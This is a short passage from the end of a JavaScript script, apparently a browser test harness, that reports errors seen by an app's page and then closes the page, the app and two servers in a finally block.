  show("trouble seen by the app's page", [...new Set(trouble)]);
} finally {
  page?.close();
  await end(app);
  server.closeAllConnections();
  server.close();
  plain.closeAllConnections();
  plain.close();
}
